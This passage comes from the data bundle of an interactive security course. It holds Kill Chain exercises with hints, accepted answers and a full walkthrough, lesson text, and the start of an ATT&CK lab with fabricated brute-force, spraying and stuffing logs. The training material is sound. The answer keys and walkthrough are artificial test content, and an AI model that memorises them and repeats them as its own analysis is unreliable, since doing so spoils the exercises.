the office had closed, somebody read five pages of the website. From which address?",detailHtml:"<code>~/case/web.log</code>"},{id:"page",title:"Which page did he read first?",type:"answer_submitted",prompt:"/....",accept:["/team.html","team.html","team"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"/contact.html",html:"This was the second one."},{k:"ans",v:"/press/new-crane-2026.html",html:"This was the last one. It gave him the subject for his mail."},{k:"prog",name:"grep"}],hints:["The lines of the log are sorted by time. Take the first one of this address.","<code>grep &#39;^198.51.100.61&#39; ~/case/web.log | head -1</code>","The first page was <strong>/team.html</strong>."],learnHtml:"The order of the pages tells you what he wanted. Which one did he open first? It tells you why the mail went to Tyler and not to somebody else: on this page stands who works with the cranes.",answer:{v:"/team.html"},titleHtml:"Which page did he read first?"},{id:"deliver",title:"**Delivery.** On 12 November, a mail with a macro document reached Tyler. At what time?",detail:"`~/case/mail.log`. Files with macros end in `.docm`",type:"answer_submitted",prompt:"HH:MM",accept:["08:41","8:41","08:41:07"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"08:09",html:"This one was rejected, and it was for Owen."},{k:"prog",name:"grep"}],hints:["A <code>.docm</code> is a document with macros. A <code>.docx</code> has none.","<code>grep docm ~/case/mail.log</code>",'It arrived at <strong>08:41</strong>, from <a href="mailto:info@crane-parts.example" target="_blank" rel="noopener noreferrer">info@crane-parts.example</a>.'],learnHtml:"Three days later the weapon arrives. How do you find it between all the normal mails? Look at the attachments. A delivery note has no reason to contain a program.",answer:{v:"08:41"},titleHtml:"<strong>Delivery.</strong> On 12 November, a mail with a macro document reached Tyler. At what time?",detailHtml:"<code>~/case/mail.log</code>. Files with macros end in <code>.docm</code>"},{id:"exploit",title:"**Exploitation.** Which program started PowerShell on his laptop?",detail:"`~/case/process.csv`",type:"answer_submitted",prompt:"Program",accept:["docwriter.exe","docwriter"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"mailbox.exe",html:"It started DocWriter, because Tyler opened the attachment. Who started PowerShell?"},{k:"ans",v:"explorer.exe",html:"This is the desktop. It starts the programs on which Tyler clicks himself."},{k:"prog",name:"cat"}],hints:["<code>cat ~/case/process.csv</code>","Look for the line with powershell.exe in the fourth column. Who stands in the third?","It was <strong>docwriter.exe</strong>, the program for documents."],learnHtml:"Eleven minutes later, Tyler opened the attachment. The file <code>process.csv</code> shows which program started which other one. Read it from top to bottom like a story, with the third column as the parent and the fourth as the child.",answer:{v:"docwriter.exe"},titleHtml:"<strong>Exploitation.</strong> Which program started PowerShell on his laptop?",detailHtml:"<code>~/case/process.csv</code>"},{id:"install",title:"**Installation.** Which program did the attacker put into a Run key, so that it starts at every sign-in?",type:"answer_submitted",prompt:"File name",accept:["tidesvc.exe","tidesvc","c:\\users\\tyler\\appdata\\roaming\\tide\\tidesvc.exe"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"reg.exe",html:"This is the tool that wrote the key, a normal part of Windows. Which program stands in the key?"},{k:"ans",v:"TideSync",html:"This is the name of the entry. Which file does it start?"},{k:"prog",name:"grep"}],hints:["Look for <code>CurrentVersion\\Run</code> in the commands.","<code>grep Run ~/case/process.csv</code>","The command writes <strong>tidesvc.exe</strong> into the key. It lies in a folder that sounds harmless."],learnHtml:"When Tyler switches off his laptop, PowerShell ends. The attacker wants to be there tomorrow as well. So he puts a program into a place that Windows reads at every sign-in. You know it from Windows 101: the Run key.",answer:{v:"tidesvc.exe"},titleHtml:"<strong>Installation.</strong> Which program did the attacker put into a Run key, so that it starts at every sign-in?"},{id:"c2",title:"**Command and control.** Which server did this program ask for orders?",detail:"`~/case/proxy.log`. The laptop of Tyler is 10.20.4.66",type:"answer_submitted",prompt:"Name of the server",accept:["cdn.tide-update.example","http://cdn.tide-update.example/c","http://cdn.tide-update.example"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"10.20.4.66",html:"This is the laptop of Tyler. Which server does it ask?"},{k:"prog",name:"grep"}],hints:["Normal surfing is GET. Programs that send something use POST.","<code>grep POST ~/case/proxy.log | head</code>","The server is <strong>cdn.tide-update.example</strong>. The name sounds like an update. Attackers like such names."],learnHtml:"His program is there, but it needs orders. It cannot be called from outside, because the firewall does not let anybody in. So it calls itself, from inside, like every browser does. That is why it stands in the log of the proxy.",answer:{v:"cdn.tide-update.example"},titleHtml:"<strong>Command and control.</strong> Which server did this program ask for orders?",detailHtml:"<code>~/case/proxy.log</code>. The laptop of Tyler is 10.20.4.66"},{id:"beat",title:"How many minutes lie between two of these requests?",type:"answer_submitted",prompt:"Minutes",accept:["10","ten","10 minutes"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"600",html:"These are seconds. The question is about minutes."},{k:"prog",name:"grep"}],hints:["<code>grep POST ~/case/proxy.log | head -5</code>","08:53:10, 09:03:10, 09:13:10 ...","There are always <strong>10</strong> minutes between them."],learnHtml:"Look at the times of these requests, one below the other. A person clicks when he wants to. This does not look like a person. Such a rhythm is one of the best signs of a program that calls home.",answer:{v:"10"},titleHtml:"How many minutes lie between two of these requests?"},{id:"act",title:"**Actions on objectives.** How many bytes left the house in the largest request?",type:"answer_submitted",prompt:"Bytes",accept:["48210112","48,210,112"],see:{t:"Reading the traces",id:"s-reading-the-traces"},near:[{k:"ans",v:"312",html:"This is the size of a normal beacon. Look for the largest one."},{k:"ans",v:"48",html:"Write the whole number of bytes, as it stands in the log."},{k:"prog",name:"sort"}],hints:["<code>sort -n -k7</code> sorts by the seventh field, as numbers.","<code>sort -n -k7 ~/case/proxy.log | tail -1</code>","On 17 November at 19:31, <strong>48210112</strong> bytes went out. That is about 48 megabytes."],learnHtml:"All these requests were small, 312 bytes each. One request is different. The last field shows how many bytes left the house. Sort by this field, and the theft stands at the end.",answer:{v:"48210112"},titleHtml:"<strong>Actions on objectives.</strong> How many bytes left the house in the largest request?"},{id:"events",title:"Now put the whole case on the second board, *Our case*",type:"simulated_state",condition:"lane.events == ok",see:{t:"A chain can break",id:"s-a-chain-can-break"},near:[{k:"if",cond:"lane.events.n >= 6",html:"Nearly. Read the red cards once more."},{k:"if",cond:"lane.events.beat == act",html:"Only 312 bytes each time. Is that theft, or a question?"}],hints:["Choose the tab <code>Our case</code>.","Which card shows that code of the attacker runs for the first time? And which one shows that he settles in?","Reconnaissance: 22:14. Weaponization: 23:05. Delivery: 08:41. Exploitation: 08:52:30. Installation: 08:52:51. Command and control: from 08:53. Actions: both cards of 17 November."],learnHtml:"You have a trace for nearly every step. Put them on the second board. One card is about the step that nobody sees: Martin found the time in the properties of the file.",answer:{steps:["Reconnaissance: 22:14.","Weaponization: 23:05.","Delivery: 08:41.","Exploitation: 08:52:30.","Installation: 08:52:51.","Command and control: from 08:53.","Actions: both cards of 17 November."]},titleHtml:"Now put the whole case on the second board, <em>Our case</em>"},{id:"days",title:"From the delivery to the theft: how many full days did you have to break the chain?",type:"answer_submitted",prompt:"Days",accept:["5","five","5 days"],see:{t:"How long was he there?",id:"s-how-long-was-he-there"},near:[{k:"ans",v:"6",html:"The sixth day was not complete."},{k:"ans",v:"8",html:"Do not begin with the visit on the website. Begin with the mail."}],hints:["Delivery: 12 November, 08:41. Theft: 17 November, 19:31.","Count the days from the 12th to the 17th.","<strong>5</strong> full days, and nearly eleven hours. In all this time the beacon was in the log."],learnHtml:"From the opening of the file to the Run key it took 30 seconds. Nobody can react so fast. But after that, the attacker had time, and so did you. How much?",answer:{v:"5"},titleHtml:"From the delivery to the theft: how many full days did you have to break the chain?"},{id:"break",title:"Next year three attacks will come. Choose measures in the **Control Board** so that each of them is stopped, and two measures wait for each",detail:"Budget: 4,500 pounds. Then press *Start the year*",type:"simulated_state",condition:"board.stopped == 3 && board.double == 3",see:{t:"A chain can break",id:"s-a-chain-can-break"},near:[{k:"if",cond:"board.stopped == 3",html:"All three are stopped, but at least one of them by a single measure. The year shows what would have happened if it had failed. Look for a pair that works against all three."},{k:"if",cond:"board.ran >= 1",html:"At least one attack got through. Look in the year at which steps it passed."}],hints:["A camera does not help against mails. Which steps come in all three attacks, whatever the way in is?","All three must install a program, and all three must call home.","Buy <code>Block unknown and new domains</code> and <code>Only allowed programs may start</code>, together 4,100 pounds. Then press <code>Start the year</code>."],learnHtml:"Now turn it round. Three attacks are planned for the next year, each on another way. Look for measures that stop an attack at a step which all three have in common. And because every measure fails sometimes, a second one shall wait behind it.",answer:{steps:["Buy <code>Block unknown and new domains</code> and <code>Only allowed programs may start</code>, together 4,100 pounds.","Then press <code>Start the year</code>."]},titleHtml:"Next year three attacks will come. Choose measures in the <strong>Control Board</strong> so that each of them is stopped, and two measures wait for each",detailHtml:"Budget: 4,500 pounds. Then press <em>Start the year</em>"},{id:"limits",title:"Three cases that do not fit well into the chain. Judge them in **Does the chain fit?**",type:"simulated_state",condition:"case.solved == 3",see:{t:"Where the chain does not fit",id:"s-where-the-chain-does-not-fit"},near:[{k:"if",cond:"case.solved == 2",html:"Two are right. One is left."},{k:"if",cond:"case.solved == 1",html:"One is right. Ask for the others: which of the seven steps did really happen?"}],hints:["Open <code>Does the chain fit?</code> and read the three cases.","Did Dylan have to break in? Did the stranger in the mail service install anything? And does &quot;installation&quot; tell Martin what to look for?","Colleague: only the last one. Password: no weapon, no malware, no installation. Two attacks: installation says nothing about how it was done."],learnHtml:"A model is a tool, and every tool is made for something. The chain was made for strangers with malware. Look at three cases, and say honestly where it does not help you.",answer:{steps:["Colleague: only the last one.","Password: no weapon, no malware, no installation.","Two attacks: installation says nothing about how it was done."]},titleHtml:"Three cases that do not fit well into the chain. Judge them in <strong>Does the chain fit?</strong>"}],flags:[],quiz:[{id:"q1",prompt:"The proxy shows a small request to the same unknown server every ten minutes. At which step is the attacker?",options:["Command and control","Weaponization","Delivery","Reconnaissance"],correct:0,explanation:"Regular, small requests are typical for a program that asks for orders. It is called a beacon. The earlier steps have all succeeded already.",promptHtml:"The proxy shows a small request to the same unknown server every ten minutes. At which step is the attacker?",optionsHtml:["Command and control","Weaponization","Delivery","Reconnaissance"],explHtml:"Regular, small requests are typical for a program that asks for orders. It is called a beacon. The earlier steps have all succeeded already."},{id:"q2",prompt:"Why is it good news that an attack needs several steps?",options:["Because the attacker gets tired and makes a pause between them, which gives you time for updates","Because each step needs another person","Because stopping one of them is enough to stop the attack","Because only the last step is dangerous"],correct:2,explanation:"He needs all of them, you need one. But do not rely on one measure alone: each of them fails sometimes.",promptHtml:"Why is it good news that an attack needs several steps?",optionsHtml:["Because the attacker gets tired and makes a pause between them, which gives you time for updates","Because each step needs another person","Because stopping one of them is enough to stop the attack","Because only the last step is dangerous"],explHtml:"He needs all of them, you need one. But do not rely on one measure alone: each of them fails sometimes."},{id:"q3",prompt:"Which step do you normally not see in your own logs?",options:["Delivery","Installation","Actions on objectives","Weaponization"],correct:3,explanation:"He builds the weapon on his own computer. At most you find a trace of it later, for example in the properties of the file.",promptHtml:"Which step do you normally not see in your own logs?",optionsHtml:["Delivery","Installation","Actions on objectives","Weaponization"],explHtml:"He builds the weapon on his own computer. At most you find a trace of it later, for example in the properties of the file."},{id:"q4",prompt:"You stopped an attack at the step command and control. What must you check?",options:["Whether the attacker has read the website again","Why delivery, exploitation and installation had not been noticed","Nothing, it was stopped","Only the firewall, because this is the place where it was stopped this time"],correct:1,explanation:"A late stop means that several earlier measures did not work. And what was installed is still on the computer.",promptHtml:"You stopped an attack at the step command and control. What must you check?",optionsHtml:["Whether the attacker has read the website again","Why delivery, exploitation and installation had not been noticed","Nothing, it was stopped","Only the firewall, because this is the place where it was stopped this time"],explHtml:"A late stop means that several earlier measures did not work. And what was installed is still on the computer."},{id:"q5",prompt:"For which case does the kill chain fit badly?",options:["A colleague who copies data with his own rights","A mail with a document that installs a program","A false download page with a changed program","A USB stick with a program that installs itself and calls home"],correct:0,explanation:"Somebody inside has skipped the break-in. The chain describes how strangers get in with malware.",promptHtml:"For which case does the kill chain fit badly?",optionsHtml:["A colleague who copies data with his own rights","A mail with a document that installs a program","A false download page with a changed program","A USB stick with a program that installs itself and calls home"],explHtml:"Somebody inside has skipped the break-in. The chain describes how strangers get in with malware."}],groups:[{title:"The steps",checks:["order"]},{title:"He looks and sends",checks:["recon","page","deliver"]},{title:"He settles in",checks:["exploit","install","c2","beat","act"]},{title:"Look at the whole",checks:["events","days","break","limits"]}],walk:`<ol>
<li>Reconnaissance, Weaponization, Delivery, Exploitation, Installation, Command and control, Actions on objectives.</li>
<li><code>grep &#39;09/Nov/2026:22&#39; ~/case/web.log</code>: 198.51.100.61.</li>
<li>The first of the five pages is <code>/team.html</code>.</li>
<li><code>grep docm ~/case/mail.log</code>: 08:41:07.</li>
<li><code>grep powershell ~/case/process.csv</code>: the parent is docwriter.exe.</li>
<li>The next lines: tidesvc.exe writes itself into the Run key.</li>
<li><code>grep 10.20.4.66 ~/case/proxy.log | grep POST</code>: cdn.tide-update.example.</li>
<li>08:53:10, 09:03:10, 09:13:10: ten minutes.</li>
<li><code>sort -n -k7 ~/case/proxy.log | tail -1</code>: 48210112 bytes.</li>
<li>Second board: one card for each step, two for the last one.</li>
<li>From 12 November 08:41 to 17 November 19:31: five full days.</li>
<li>Control Board: <code>Block unknown and new domains</code> and <code>Only allowed programs may start</code>, together 4,100 pounds. Then start the year.</li>
<li>Does the chain fit?: only the last step, no weapon, and it does not say how.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The seven steps of an attack, and what happens in each</li>
<li>Which trace each step leaves, and in which log</li>
<li>Why an attacker needs all steps, and you need only one</li>
<li>Where this model stops being useful</li>
</ul>
<h2 id="s-seven-steps">Seven steps</h2>
<p>In 2011, three people of the company Lockheed Martin published a paper about attacks on their network. They had seen that these attacks always ran in the same order, and borrowed a word from the military: a <strong>kill chain</strong> is the row of steps from finding a target to hitting it.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>What the attacker does</th>
<th>Where you may see it</th>
</tr>
</thead>
<tbody><tr>
<td>1. <strong>Reconnaissance</strong></td>
<td>Collects information about the victim: names, partners, systems</td>
<td>Log of the website, often nowhere</td>
</tr>
<tr>
<td>2. <strong>Weaponization</strong></td>
<td>Builds the weapon at home, for example a document with a hidden program</td>
<td>Nowhere. At most later, in the properties of the file</td>
</tr>
<tr>
<td>3. <strong>Delivery</strong></td>
<td>Sends it: by mail, website, USB stick</td>
<td>Mail server, proxy</td>
</tr>
<tr>
<td>4. <strong>Exploitation</strong></td>
<td>His code runs for the first time, through a hole or through a person who clicks</td>
<td>Log of programs</td>
</tr>
<tr>
<td>5. <strong>Installation</strong></td>
<td>Settles in, so that a restart does not throw him out</td>
<td>Log of programs, registry, scheduled tasks</td>
</tr>
<tr>
<td>6. <strong>Command and control</strong> (C2)</td>
<td>His program asks him for orders</td>
<td>Proxy, firewall, DNS</td>
</tr>
<tr>
<td>7. <strong>Actions on objectives</strong></td>
<td>Does what he came for: steal, encrypt, destroy</td>
<td>File server, proxy, and often the customers</td>
</tr>
</tbody></table></div>
<p>(Weaponization is American spelling. The names of the steps are always written like this.)</p>
<h2 id="s-a-chain-can-break">A chain can break</h2>
<p>Each step needs the one before it. If the mail does not arrive, nobody can open it. If the program cannot call home, he cannot give orders. So for you it is enough to stop <strong>one</strong> step.</p>
<p>Two rules follow from this:</p>
<ul>
<li><strong>The earlier, the cheaper.</strong> A blocked mail costs nothing. A blocked connection to the outside means: his program is already in the house, and somebody has to clean up.</li>
<li><strong>Never rely on one link.</strong> Each measure fails sometimes. So put measures at different steps. If one does not work, the next one waits. This is <strong>defence in depth</strong>.</li>
</ul>
<p>And when you have stopped an attack at step 6, do not only be happy. Ask why steps 3, 4 and 5 went through.</p>
<h2 id="s-reading-the-traces">Reading the traces</h2>
<p>For every step you need another log. They fit together by time and by the address of the computer.</p>
<p><strong>Website</strong>, one line per request. The first field is the address of the visitor, the seventh is the page:</p>
<pre><code>198.51.100.61 - - [09/Nov/2026:22:14:03 +0000] &quot;GET /... HTTP/1.1&quot; 200 5120

grep &#39;09/Nov/2026:22&#39; ~/case/web.log                 only 22:00 to 22:59 on 9 November
</code></pre>
<p><strong>Mail:</strong> <code>grep docm ~/case/mail.log</code> finds documents with macros. A <strong>macro</strong> is a small program inside of a document.</p>
<p><strong>Programs.</strong> In <code>process.csv</code> each line has time, user, parent, program and command. The <strong>parent</strong> is the program that started the other one. A program for documents that starts PowerShell is nearly always an attack.</p>
<p><strong>Proxy.</strong> All web requests of the office go through it. The last field is the number of bytes that were sent <em>out</em>:</p>
<pre><code>2026-11-12 08:53:10 10.20.4.66 POST http://... 200 312

grep 10.20.4.66 ~/case/proxy.log | grep POST         what did this computer send?
sort -n -k7 ~/case/proxy.log | tail -3               the three largest requests
</code></pre>
<p>Small requests with the same distance in time are a <strong>beacon</strong>, like the light of a lighthouse. People do not surf like that. Programs do.</p>
<h2 id="s-how-long-was-he-there">How long was he there?</h2>
<p>The time between the first success of an attacker and the moment when somebody notices him is called <strong>dwell time</strong>. In this case, a few seconds were enough for steps 4 and 5. But then he waited for days, until the evening of the theft. During all this time the beacon was in the log, and nobody looked.</p>
<p>This is normal. Delivery to installation takes minutes. What follows takes days or weeks. There lies your chance.</p>
<h2 id="s-where-the-chain-does-not-fit">Where the chain does not fit</h2>
<p>The model is from 2011, and made for one kind of attack: a stranger brings malware into a network. It does not fit well when</p>
<ul>
<li>somebody is <strong>inside already</strong>, such as a colleague with normal rights,</li>
<li>a <strong>stolen password</strong> is enough, and nothing is installed at all,</li>
<li>you want to know <strong>how</strong> something was done. &quot;Installation&quot; can be a Run key, a scheduled task or a new service. For an alarm this is a great difference.</li>
</ul>
<p>So use the chain for the question &quot;how far did he get?&quot;, and to explain an attack to other people. For the question &quot;how exactly?&quot; there is ATT&amp;CK, in the next lab.</p>
<p>There are newer relatives, such as the <strong>Unified Kill Chain</strong> with 18 phases, which mixes the chain with ATT&amp;CK. You will meet the name. The idea stays the same.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html" target="_blank" rel="noopener noreferrer">Lockheed Martin: Cyber Kill Chain</a></li>
<li><a href="https://www.lockheedmartin.com/content/dam/lockheed-martin/rms/documents/cyber/LM-White-Paper-Intel-Driven-Defense.pdf" target="_blank" rel="noopener noreferrer">The paper of 2011 (PDF): Hutchins, Cloppert, Amin</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"03-attack-matrix",title:"ATT&CK: tactics and techniques",summary:"Fifteen reasons, more than two hundred ways, and countless real examples. Learn to move around in the most used map of attacks, read a page of it like a professional, and tell three very similar attacks apart by their traces.",track:"core",difficulty:"beginner",estimated_minutes:55,tags:["mitre att&ck","tactics","techniques","procedures","sub-techniques","mitigations","detection","brute force"],objectives:["Tell tactic, technique and procedure apart","Find a technique by its number or by a word","Read a technique page: tactics, platforms, mitigations, detection","Tell password guessing spraying and stuffing apart in a log","Translate an old number into the current one"],standards:{mitre_attack:["T1110.001","T1110.003","T1110.004","T1078","T1685"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["atlas","lanes","terminal","files","guide"],open:["atlas"],banner:!1,notify:{title:"Three strange nights",body:"Martin: Our test page for sign-ins writes down everything, even a fingerprint of the password that was tried. Last Monday three different people played with it. I have put the logs into the folder signins. I would like to report them with the right numbers. Do you know this ATT&CK?",icon:"atlas"},files:[{path:"/home/learner/signins/README",age:0,content:`One line per try: time, user, address, fingerprint of the password, result.
The same fingerprint (pw=) means the same password.
The test page is a copy. Nobody can get any further with it.
`},{path:"/home/learner/signins/night-a.log",age:0,content:`2026-11-16 01:12:03 user=martin from=203.0.113.9 pw=095918bf result=fail
2026-11-16 01:12:06 user=martin from=203.0.113.9 pw=61082d3a result=fail
2026-11-16 01:12:09 user=martin from=203.0.113.9 pw=826be618 result=fail
2026-11-16 01:12:13 user=martin from=203.0.113.9 pw=36f72c73 result=fail
2026-11-16 01:12:18 user=martin from=203.0.113.9 pw=99846c4e result=fail
2026-11-16 01:12:20 user=martin from=203.0.113.9 pw=0dbbcb93 result=fail
2026-11-16 01:12:22 user=martin from=203.0.113.9 pw=18ee0ec0 result=fail
2026-11-16 01:12:27 user=martin from=203.0.113.9 pw=cb521bf3 result=fail
2026-11-16 01:12:31 user=martin from=203.0.113.9 pw=ce83e576 result=fail
2026-11-16 01:12:34 user=martin from=203.0.113.9 pw=677d1f90 result=fail
2026-11-16 01:12:37 user=martin from=203.0.113.9 pw=95f240f7 result=fail
2026-11-16 01:12:42 user=martin from=203.0.113.9 pw=fd482df7 result=fail
2026-11-16 01:12:47 user=martin from=203.0.113.9 pw=4c567b03 result=fail
2026-11-16 01:12:52 user=martin from=203.0.113.9 pw=71f9e5b8 result=fail
2026-11-16 01:12:55 user=martin from=203.0.113.9 pw=f8ff3676 result=fail
2026-11-16 01:12:58 user=martin from=203.0.113.9 pw=6caffd0c result=fail
2026-11-16 01:13:01 user=martin from=203.0.113.9 pw=93fda36a result=fail
2026-11-16 01:13:06 user=martin from=203.0.113.9 pw=3aef1c53 result=fail
2026-11-16 01:13:08 user=martin from=203.0.113.9 pw=5864c1c3 result=fail
2026-11-16 01:13:10 user=martin from=203.0.113.9 pw=34d0fe11 result=fail
2026-11-16 01:13:13 user=martin from=203.0.113.9 pw=e295c618 result=fail
2026-11-16 01:13:15 user=martin from=203.0.113.9 pw=c76b9b82 result=fail
2026-11-16 01:13:19 user=martin from=203.0.113.9 pw=a3312d76 result=fail
2026-11-16 01:13:21 user=martin from=203.0.113.9 pw=9c0f8ca9 result=fail
2026-11-16 01:13:25 user=martin from=203.0.113.9 pw=ea88117b result=fail
2026-11-16 01:13:30 user=martin from=203.0.113.9 pw=67bb8640 result=fail
2026-11-16 01:13:35 user=martin from=203.0.113.9 pw=646496c1 result=fail
2026-11-16 01:13:40 user=martin from=203.0.113.9 pw=b6257e02 result=fail
2026-11-16 01:13:45 user=martin from=203.0.113.9 pw=8c19eb9c result=fail
2026-11-16 01:13:50 user=martin from=203.0.113.9 pw=e254fb09 result=fail
2026-11-16 01:13:53 user=martin from=203.0.113.9 pw=ec02bc18 result=fail
2026-11-16 01:13:57 user=martin from=203.0.113.9 pw=b99ce13c result=fail
2026-11-16 01:13:59 user=martin from=203.0.113.9 pw=c4c162e0 result=fail
2026-11-16 01:14:01 user=martin from=203.0.113.9 pw=dec05b82 result=fail
2026-11-16 01:14:04 user=martin from=203.0.113.9 pw=fc069eb0 result=fail
2026-11-16 01:14:09 user=martin from=203.0.113.9 pw=948dbaa0 result=fail
2026-11-16 01:14:12 user=martin from=203.0.113.9 pw=92dd1776 result=fail
2026-11-16 01:14:16 user=martin from=203.0.113.9 pw=ee3b8c69 result=fail
2026-11-16 01:14:21 user=martin from=203.0.113.9 pw=5c624a90 result=fail
2026-11-16 01:14:25 user=martin from=203.0.113.9 pw=0a794b23 result=fail
2026-11-16 01:14:30 user=martin from=203.0.113.9 pw=f64fb257 result=fail
2026-11-16 01:14:35 user=martin from=203.0.113.9 pw=3972d5cd result=fail
2026-11-16 01:14:39 user=martin from=203.0.113.9 pw=2e459bb0 result=fail
2026-11-16 01:14:44 user=martin from=203.0.113.9 pw=4d585d08 result=fail
2026-11-16 01:14:47 user=martin from=203.0.113.9 pw=36ce731a result=fail
2026-11-16 01:14:51 user=martin from=203.0.113.9 pw=fdb291b8 result=fail
2026-11-16 01:14:53 user=martin from=203.0.113.9 pw=137a1b6f result=fail
2026-11-16 01:14:57 user=martin from=203.0.113.9 pw=ce02a3c8 result=fail
2026-11-16 01:15:00 user=martin from=203.0.113.9 pw=5f60bfad result=fail
2026-11-16 01:15:04 user=martin from=203.0.113.9 pw=ae3749be result=fail
2026-11-16 01:15:06 user=martin from=203.0.113.9 pw=96e12079 result=fail
2026-11-16 01:15:09 user=martin from=203.0.113.9 pw=c1aae623 result=fail
2026-11-16 01:15:13 user=martin from=203.0.113.9 pw=de5c1407 result=fail
2026-11-16 01:15:17 user=martin from=203.0.113.9 pw=ce772729 result=fail
2026-11-16 01:15:19 user=martin from=203.0.113.9 pw=9f767439 result=fail
2026-11-16 01:15:21 user=martin from=203.0.113.9 pw=de40e337 result=fail
2026-11-16 01:15:26 user=martin from=203.0.113.9 pw=5a80aa0e result=fail
2026-11-16 01:15:31 user=martin from=203.0.113.9 pw=e3950aaa result=fail
2026-11-16 01:15:33 user=martin from=203.0.113.9 pw=d5077146 result=fail
2026-11-16 01:15:37 user=martin from=203.0.113.9 pw=34b48d04 result=fail
2026-11-16 01:15:39 user=martin from=203.0.113.9 pw=6284ddf2 result=fail
2026-11-16 01:15:44 user=martin from=203.0.113.9 pw=4d2413d4 result=fail
2026-11-16 01:15:47 user=martin from=203.0.113.9 pw=8c591e9a result=fail
2026-11-16 01:15:49 user=martin from=203.0.113.9 pw=47f7c8f4 result=fail
`},{path:"/home/learner/signins/night-b.log",age:0,content:`2026-11-16 02:30:11 user=mary from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:30:58 user=martin from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:32:07 user=paige from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:32:53 user=lily from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:33:20 user=tyler from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:33:42 user=owen from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:34:40 user=jason from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:35:39 user=grace from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:36:47 user=dylan from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:37:09 user=ruth from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:37:53 user=colin from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:38:58 user=nora from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:39:55 user=frank from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:40:36 user=helen from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:41:31 user=peter from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:42:08 user=susan from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:43:00 user=walter from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:43:35 user=edith from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:43:57 user=simon from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:44:36 user=carol from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:44:56 user=roger from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:45:20 user=alice from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:45:46 user=keith from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 02:46:44 user=joan from=198.51.100.140 pw=424b75ab result=fail
2026-11-16 03:32:38 user=mary from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:33:00 user=martin from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:33:32 user=paige from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:34:18 user=lily from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:34:56 user=tyler from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:35:55 user=owen from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:36:31 user=jason from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:37:00 user=grace from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:38:04 user=dylan from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:38:26 user=ruth from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:39:07 user=colin from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:39:47 user=nora from=198.51.100.140 pw=204294a2 result=ok
2026-11-16 03:40:30 user=frank from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:40:58 user=helen from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:41:42 user=peter from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:42:26 user=susan from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:43:15 user=walter from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:44:08 user=edith from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:44:52 user=simon from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:45:53 user=carol from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:46:51 user=roger from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:47:54 user=alice from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:48:49 user=keith from=198.51.100.140 pw=204294a2 result=fail
2026-11-16 03:49:15 user=joan from=198.51.100.140 pw=204294a2 result=fail
`},{path:"/home/learner/signins/night-c.log",age:0,content:`2026-11-16 04:02:40 user=j.barker@freemail.example from=192.0.2.201 pw=8f934510 result=fail
2026-11-16 04:02:42 user=annie.w@post.example from=192.0.2.201 pw=3fb378ad result=fail
2026-11-16 04:02:45 user=sam_field@freemail.example from=192.0.2.201 pw=a4ac1cbf result=fail
2026-11-16 04:02:48 user=k.holloway@mail.example from=192.0.2.201 pw=0cd69c5e result=fail
2026-11-16 04:02:50 user=boatfan77@post.example from=192.0.2.201 pw=ee48ed35 result=fail
2026-11-16 04:02:52 user=m.pearce@freemail.example from=192.0.2.201 pw=6abdc14b result=fail
2026-11-16 04:02:54 user=lena.cross@freemail.example from=192.0.2.201 pw=1f3945a0 result=fail
2026-11-16 04:02:56 user=tom.ashby@mail.example from=192.0.2.201 pw=cdb4b6f2 result=fail
